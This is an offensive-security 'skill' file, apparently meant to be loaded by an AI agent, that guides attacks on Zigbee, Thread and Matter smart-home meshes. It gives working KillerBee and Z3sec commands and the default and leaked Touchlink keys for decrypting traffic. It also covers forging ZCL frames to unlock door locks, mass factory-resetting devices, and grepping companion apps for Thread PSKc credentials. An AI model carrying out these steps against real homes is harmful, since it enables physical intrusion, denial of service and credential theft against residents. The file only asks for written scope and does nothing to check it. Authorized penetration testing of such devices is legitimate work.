---
name: offensive-zigbee-thread-matter
description: 'Attacks the IEEE 802.15.4 mesh protocols behind most smart-home and building
  automation: Zigbee, Thread, and Matter. Covers 2.4 GHz channel 11-26 sniffing with a TI CC2531
  / CC2652 / Sonoff Zigbee Dongle-E or ApiMote, the KillerBee toolkit (zbstumbler, zbid, zbdump,
  zbreplay, zbassocflood), Touchlink commissioning abuse with the leaked well-known transport key
  and the legacy ZigBeeAlliance09 trust-center link key, network-key capture during device joins,
  ZCL/ZHA cluster command injection against locks and lighting, Z3sec inter-PAN attacks, Thread
  PSKc/commissioner-credential theft and 6LoWPAN routing abuse, and Matter setup-code replay plus
  BLE-commissioning MITM. Use when targeting Zigbee door locks, lighting, or sensor meshes, Thread
  networks, or Matter onboarding. Activates for 802.15.4, Zigbee, Touchlink, KillerBee, zbdump,
  Z3sec, ZCL, Thread, PSKc, and Matter commissioning.

  '
domain: cybersecurity
subdomain: wireless-security
tags:
- zigbee
- thread
- matter
- 802.15.4
- touchlink
- killerbee
- zcl
- z3sec
- ATT&CK-T1557
- ATT&CK-T1040
- ATT&CK-T1600
- ATT&CK-T1200
version: 1.0.0
author: 'Kai Aizen (SnailSploit/Claude-Red, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1557
- T1040
- T1600
- T1200
related_skills:
- offensive-bluetooth-ble
- offensive-iot
- offensive-z-wave
- offensive-lorawan-sub-ghz
---
# Offensive: Zigbee / Thread / Matter Attacks

## When to Use

Use this skill when the target runs an **IEEE 802.15.4** mesh — the substrate under most "smart
home" and light commercial building-automation gear. The three protocols differ sharply in security
posture, and knowing which one you face is the whole engagement:

- **Zigbee** — widely deployed, and the productive target. Its long-standing key-handling issues
  (Touchlink's leaked well-known key, the legacy default trust-center link key, network keys sent
  during commissioning) make joins and cluster commands attackable on real consumer devices.
- **Thread** — modern, IPv6/6LoWPAN, commissioner-distributed **PSKc**, stronger defaults. The
  attack shifts to credential theft (from companion apps/commissioners) and routing abuse.
- **Matter** — unifies onboarding over BLE + Wi-Fi/Thread with strong crypto, but early
  implementations leak on setup-code reuse and BLE-commissioning MITM.

High-value targets: Zigbee door locks and garage/gate modules, lighting/strips (Touchlink), and
sensor/alarm meshes. Thread/Matter targets are mostly credential- and implementation-driven.

**Authorization:** Touchlink factory-reset, device-stealing, and cluster injection change or brick
real devices and can mass-disrupt a home. Confirm the mesh, channel, physical area, and that active
802.15.4 transmission (not just sniffing) is in written scope.

## Prerequisites

- An 802.15.4 radio: TI **CC2531** (cheap, KillerBee-friendly), **CC2652/CC2652P** (Sonoff Zigbee
  Dongle-E — modern, well-supported), an **ApiMote** (KillerBee dev board, scapy-dot15d4), or a
  CC2540 for Zigbee+BLE. A HackRF gives lower-level flexibility.
- **KillerBee** (`zbstumbler`, `zbid`, `zbdump`, `zbreplay`, `zbassocflood`, `zbwireshark`) and
  `scapy` with the `dot15d4`/`zigbee` contrib layers.
- **Z3sec** for Zigbee 3.0 inter-PAN/Touchlink attacks; **Wireshark** with the dot15d4 + zbee_nwk
  dissectors.
- For Thread/Matter: the companion app (`adb`+`jadx`, see `offensive-mobile`) and a BLE sniffer for
  Matter commissioning (see `offensive-bluetooth-ble`).

## The Proof Gate (read first — non-negotiable)

**Sniffing a mesh is not compromising it, and a captured frame is not a recovered key.** Ground
every claim in a key you decrypted with, a device whose state you changed, or a credential you stole.

**NOT a finding:**
- A `zbstumbler`/`zbdump` capture of encrypted traffic — that is recon; you cannot read it yet.
- "Touchlink is present" — you must show a device you factory-reset or joined to your network.
- A frame counter or PAN ID enumerated — metadata, not access.
- On Thread/Matter: "commissioning uses BLE" — that is design; a leaked PSKc or a MITM'd commission
  is the finding.

**IS a finding:**
- A recovered network key (Touchlink well-known key, ZigBeeAlliance09 default, or captured join) that
  decrypts the mesh in Wireshark.
- A Touchlink/Z3sec factory-reset or network-steal of a real device, demonstrated.
- A ZCL cluster command (unlock, on/off) you injected that the target acted on.
- A stolen Thread PSKc reused to join, or a Matter setup-code replayed into an open commissioning
  window.

If the mesh is Zigbee 3.0 with install-code-only joining, Thread with a protected PSKc, or Matter
with a closed commissioning window, say so and pivot to firmware/companion-app extraction.

## Workflow

### Step 1 — Identify networks and channels
```bash
# KillerBee: scan 2.4 GHz 802.15.4 channels for beacons/coordinators
zbstumbler                       # sweep channels 11-26, list PAN IDs + coordinators
zbid -i /dev/ttyUSB0             # identify the attached KillerBee device/firmware
```
Record PAN ID, channel, and the coordinator's short/extended address for the target mesh.

### Step 2 — Sniff the target channel
```bash
zbdump -c 15 -w mesh.pcap        # capture channel 15 to pcap
wireshark mesh.pcap              # dot15d4 + zbee_nwk dissectors
```
In Wireshark you will see frame counters, NWK/APS headers, and — once you supply a key — decrypted
ZCL commands. Traffic is AES-CCM* encrypted until you recover a key.

### Step 3 — Recover a network key
```bash
# Path A: capture a device join; the network key may transit encrypted under a link key.
zbdump -c 15 -w join.pcap        # capture during a (triggered or natural) join

# Path B: try known/default link keys in Wireshark to decrypt:
#   Legacy trust-center link key (Zigbee 1.x / HA):  ZigBeeAlliance09
#   Touchlink well-known transport key:              0x9F559A553B7A6B2C5C4FBB4E84956F3D
# Wireshark: Preferences -> Protocols -> ZigBee -> Pre-configured Keys (add the key, type = link)
```
Once the network key is recovered, all mesh traffic decrypts and you can craft valid frames.

### Step 4 — Touchlink / inter-PAN abuse (Zigbee 3.0 lighting)
```bash
git clone https://github.com/IoTsec/Z3sec && cd Z3sec
# Reset a victim device out of its network (DoS / detach), using the well-known Touchlink key
python3 z3sec_touchlink --reset --channel 15 --target <short_addr>
# Or scan/steal: join a nearby Touchlink device to your own network
python3 z3sec_touchlink --scan --channel 15
```
Touchlink accepts commissioning from any radio holding the leaked key at close range — factory-reset,
steal, or hijack consumer bulbs/strips.

### Step 5 — ZCL / ZHA cluster command injection
```python
# With the network key, forge a valid ZCL frame (scapy dot15d4 + zigbee contrib)
from scapy.contrib.dot15d4 import Dot15d4FCS, Dot15d4Data
from scapy.contrib.zigbee import ZigbeeNWK, ZigbeeAppDataPayload, ZigbeeClusterLibrary
# Build NWK/APS with the recovered key, target the DoorLock (0x0101) or OnOff (0x0006) cluster,
# then transmit via the KillerBee interface (zbsendpkt / killerbee API).
```
The same primitive unlocks a door, toggles a switch, or floods the mesh with control traffic — issued
as a legitimate node once you hold the key.

### Step 6 — Thread / Matter paths
```bash
# Thread: the network key never crosses the air in plaintext; steal the commissioner PSKc instead.
# Pull the commissioner/companion app and grep for the stored credential:
adb pull /data/app/com.vendor.home/base.apk . && jadx -d src base.apk
grep -rniE "pskc|commissioner|networkkey|meshcop" src/

# Matter: if the commissioning window is open, replay the setup code; else MITM the BLE commission.
# (See offensive-bluetooth-ble for the BLE sniff/relay during onboarding.)
```

## Protocol Security Reference

| Protocol | Join/commissioning security | Primary attack surface |
|---|---|---|
| Zigbee (legacy HA 1.x) | Default TC link key `ZigBeeAlliance09` | Decrypt joins, forge cluster commands |
| Zigbee 3.0 (Touchlink) | Leaked well-known transport key | Factory-reset, steal, hijack lighting |
| Zigbee 3.0 (install codes) | Per-device install code | Strong — pivot to firmware for the code |
| Thread | Commissioner-distributed PSKc (ECJ-PAKE) | PSKc theft from apps; 6LoWPAN routing abuse |
| Matter | Setup code + BLE commissioning, fabric attestation | Setup-code reuse/replay, BLE-commission MITM |

## Validation Gate (before reporting)

1. **What did you actually do?** A network key you decrypted traffic with, a device you reset/stole
   via Touchlink, a ZCL command the target acted on, or a stolen/replayed Thread/Matter credential.
   An encrypted capture or an enumerated PAN ID is not a finding.
2. **What does the victim lose?** Physical control (lock/lighting), full mesh confidentiality (all
   traffic decryptable), or availability (mass factory-reset). Distinguish a lock opening from a bulb
   toggle and state severity.
3. **Reproducible in scope?** The PAN ID/channel and device are as recorded, the key was genuinely
   recovered (not assumed), and a second operator can repeat it from these steps.

## Key Concepts

| Term | Definition |
|------|-----------|
| **802.15.4** | The PHY/MAC (2.4 GHz ch 11-26) under Zigbee, Thread, and Matter-over-Thread |
| **Touchlink** | Zigbee 3.0 proximity commissioning using a leaked well-known transport key |
| **Trust-center link key** | Key protecting the network-key handoff at join; legacy default = ZigBeeAlliance09 |
| **ZCL** | Zigbee Cluster Library — the command layer (OnOff, DoorLock, Level) you can forge |
| **PSKc** | Thread's commissioner pre-shared key; the credential to steal (network key stays off-air) |
| **Install code** | Per-device secret enabling a secure Zigbee 3.0 join; defeats key-capture attacks |

## Tools & Systems

- **KillerBee (zbstumbler/zbid/zbdump/zbreplay/zbassocflood)** — discovery, capture, replay, DoS
- **CC2531 / CC2652 / Sonoff Dongle-E / ApiMote** — the 802.15.4 sniffing/injection radios
- **Z3sec** — Zigbee 3.0 Touchlink/inter-PAN reset, scan, and steal
- **scapy dot15d4 + zigbee contrib** — craft valid NWK/APS/ZCL frames once you hold the key
- **Wireshark (dot15d4 + zbee_nwk)** — decrypt with configured keys and read cluster commands
- **adb + jadx** — recover Thread PSKc / vendor credentials from the companion app

## Common Pitfalls

- **Calling an encrypted capture a compromise.** Without a recovered key you have nothing readable —
  key recovery is the pivot, not the sniff.
- **Assuming Touchlink always works.** It is proximity-bound and disabled/limited on many modern
  hubs; install-code joins defeat it entirely.
- **Reusing default keys blindly.** ZigBeeAlliance09 only decrypts legacy HA networks; modern
  networks rotate — confirm which key actually decrypts.
- **Mass factory-resetting live devices.** That is a destructive DoS on a real home — keep it in
  scope and expect it to be noticed.
- **Treating Thread like Zigbee.** Thread's network key does not cross the air; chasing an "over-air
  key capture" wastes time — go for the PSKc.
- **Ignoring the Matter BLE leg.** Matter commissioning starts over BLE; the MITM window is there,
  not on 802.15.4.

## Related Skills & Chains

- **offensive-bluetooth-ble** — Matter's initial commissioning runs over BLE; use the BLE MITM/relay
  skill to attack onboarding.
- **offensive-iot** — firmware extraction recovers a Zigbee install code, a hardcoded network key, or
  the Thread PSKc when the on-air/app paths stall.
- **offensive-z-wave** — the sibling sub-GHz smart-home mesh; homes often mix both, so enumerate
  802.15.4 and Z-Wave together.
- **offensive-lorawan-sub-ghz** — for building/industrial deployments that pair 802.15.4 sensors with
  sub-GHz backhaul.

---
*Adapted under MIT from Claude-Red (github.com/SnailSploit/Claude-Red, author Kai Aizen /
SnailSploit), re-authored into Hannibal's skill format. Techniques synthesized from public research
(Zillner/Strobel Zigbee security work, the KillerBee toolkit, Morgner et al. Touchlink/Z3sec
research) and the Connectivity Standards Alliance Zigbee/Matter and Thread Group specifications.*
